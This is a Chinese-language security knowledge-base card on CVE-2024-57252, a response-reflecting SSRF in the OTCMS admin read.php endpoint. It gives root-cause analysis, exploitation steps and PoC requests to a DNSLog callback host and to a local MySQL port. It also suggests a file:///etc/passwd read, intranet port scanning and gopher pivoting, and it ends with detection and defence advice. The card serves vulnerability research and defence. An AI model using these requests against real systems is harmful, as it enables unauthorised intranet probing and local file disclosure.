---
id: web-generic-ssrf-otcms-announcontent-curl-response-reflect
title: OTCMS <= V7.46 /admin/read.php mudi=announContent：url 经 ReqUrl::UseCurl 后回显响应，非盲 SSRF 读内网服务 banner（CVE-2024-57252）
type: scenario
domain: web
path: web/generic/ssrf
technique: otcms-announcontent-curl-ssrf-response-reflect
tags:
- php
- ssrf
- otcms
- cms
- curl
- intranet
- cve-2024-57252
affected_versions: OtCMS <= V7.46（CVE 描述标记）
cve: CVE-2024-57252
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1064
  verified_at: '2026-12-11T12:54:54+08:00'
  notes: 已对照全文与8图核对：CVE-2024-57252描述图明确OtCMS<=V7.46于/admin/read.php存在SSRF可任意读取系统文件，故保留affected_versions；mudi=announContent经UseAuto默认分支走UseCurl且echo note回显，图8实测127.0.0.1:3306回显MySQL5.7.26 banner，非盲成立；file读取仅为CVE描述与机制推断未实演，卡内已标注；请求截图无Cookie，鉴权前提未明确，卡内已如实说明；与既有OTCMS盲SSRF卡为不同分支不同危害，force理由成立
url: /docs/web/generic/ssrf/web-generic-ssrf-otcms-announcontent-curl-response-reflect/
draft: false
kb_aliases:
- CVE-2024-57252
- 网钛CMS read.php SSRF
- OTCMS announContent SSRF
- classReqUrl UseCurl 回显
- read.php mudi=announContent
- 非盲 SSRF 读 MySQL banner
---

## 一句话结论

OTCMS（网钛CMS）<= V7.46 的 `/admin/read.php` 在 `mudi=announContent` 分支把 `$_GET['url']` 原样交给 `ReqUrl::UseAuto(0,'GET',$url)`，默认分支走 `UseCurl` 的 `curl_setopt(CURLOPT_URL, $url)`；与同文件其他盲 SSRF 分支不同，该分支在请求成功时 `echo($retArr['note'])` 把 curl 拿到的响应正文回显给攻击者，因此可直接读取内网服务响应（原文实测读出 `127.0.0.1:3306` 的 MySQL banner）并用于内网探测，CVE 描述称还可任意读取系统文件（原文未实演 file 协议读取）。

## 原理

- **入口与分发**：`admin/read.php` 按 `mudi` 参数 switch 分发；`mudi=announContent` 调用 `AnnounContent()`。
- **参数直通**：`AnnounContent()` 中 `$url = trim(@$_GET['url'])`，无协议/域/内网地址校验，直接 `ReqUrl::UseAuto(0, 'GET', $url)`。
- **落到 curl sink**：`UseAuto` 的 `$seMode=0` 走 `default`：`extension_loaded('curl')` 时先 `self::UseCurl($method, $url, $charset, $dataArr)`；`UseCurl` 内 `curl_setopt($ch, CURLOPT_URL, $url)`、`CURLOPT_RETURNTRANSFER=1`、连接超时 80s、总超时 150s、HTTP_VERSION 1.0，https 时跳过证书校验，最后 `$data = curl_exec($ch)`。
- **非盲的关键**：`AnnounContent()` 在 `$retArr['res']` 为真时 `echo($retArr['note'])`，而 `note` 即 `curl_exec` 返回的响应体；因此攻击者能在 HTTP 响应里看到内网服务返回内容（原文截图 `url=http://127.0.0.1:3306` 直接回显 MySQL 5.7.26 握手包错误信息），这比同产品 getSignal 分支的盲延迟探测危害更大。
- **文件读取**：CVE 描述写“可任意读取系统文件”；机制上 `UseCurl` 未限制 `CURLOPT_PROTOCOLS`，libcurl 默认支持 `file://`，若目标 libcurl 未裁剪协议，`url=file:///etc/passwd` 类请求可把本地文件内容经 `note` 回显。原文只演示了 http 探测与内网 banner 读取，file 读取未实演。
- **CVE 与版本**：CVE-2024-57252 描述为 OtCMS <= V7.46 在 /admin/read.php 存在 SSRF、可任意读取系统文件；原文测试环境为 V6.71 build 20230111（测试环境版本，不代表受影响区间）。

## 触发条件

- 目标为 OTCMS <= V7.46（按 CVE 描述），`admin/read.php` 可达。
- 目标 PHP 启用 curl 扩展（`extension_loaded('curl')`），否则退化到 Snoopy/fsockopen/fopen 分支，回显行为需另测。
- 目标可出站访问攻击者指定地址/内网目标；curl 未限制协议时可用 file:// 等读取本地资源。
- 原文演示需要后台环境（登录 /admin）；请求截图未显示 Cookie，是否需要有效后台会话原文未明确说明，复测时应分别验证带/不带会话。

## 利用步骤

1. 访问 `/admin/read.php?mudi=announContent&url=http://<dnslog 子域>`，在 DNSLog 平台确认服务端发起请求（原文实测有回连记录）。
2. 把 `url` 指向内网地址与端口（如 `http://127.0.0.1:3306`），观察 HTTP 响应正文是否包含目标服务返回内容（原文读出 MySQL banner）。
3. 对常见端口批量探测，依据响应正文/错误差异判定内网服务；对确认服务进一步构造协议交互。
4. 在允许 file 协议时尝试 `url=file:///etc/passwd` 等读取系统文件（原文未实演，需目标 libcurl 支持且未限制协议）。
5. 也可指向公网可控服务验证回显能力，确认非盲后再做内网横向。

## PoC

```http
GET /OTCMS/admin/read.php?mudi=announContent&url=http://b193h3.dnslog.cn HTTP/1.1
Host: target

GET /OTCMS/admin/read.php?mudi=announContent&url=http://127.0.0.1:3306 HTTP/1.1
Host: target
```

```text
# 原文实测：第一个请求在 DNSLog 留下回连记录；
# 第二个请求响应正文回显 MySQL 5.7.26 握手错误信息（banner 泄露）。
```

## 变体与关联

- 与库内 OTCMS 盲 SSRF 卡同产品同 sink：既有卡覆盖 `/admin/read.php?mudi=getSignal&signalUrl=` 与 `/admin/readDeal.php?mudi=readQrCode&img=`，两者只用于延迟探测、无响应正文；本卡是 `mudi=announContent` 分支且回显响应，属非盲 SSRF，触发条件与危害不同。
- 同一 `ReqUrl::UseAuto` 的其他模块（公告、采集、自动更新等）如把用户参数传入 `$url`，均可能复用同一 sink；`UseSnoopy`/`UseFsockopen`/`UseFopen` 分支危害取决于函数是否返回响应体。
- 若 curl 限制协议，可尝试 `http` 重定向到内网、`gopher` 等；若出站被限制，可改探测本机回环。
- 关联：SSRF 读内网服务与协议利用见 web/generic/ssrf 下其他卡；CVE-2024-57252 记录中的“读取系统文件”对应 file 协议场景。

## 检测与防御

- 检测：`/admin/read.php` 的 `url` 参数出现非预期协议/内网地址；应用进程向外或回环发起任意 HTTP/TCP 连接；响应正文出现内网服务 banner（如 MySQL 握手信息）；同一会话短时间内探测多个内网端口。
- 防御：对 `url` 做协议（仅 http/https）与域名白名单校验；解析目标 IP 并拒绝内网/回环/元数据网段；`curl_setopt` 限制 `CURLOPT_PROTOCOLS`、禁止跟随跳转到内网、关闭 `file` 等协议；后台功能加鉴权与频率限制；限制应用出站访问。
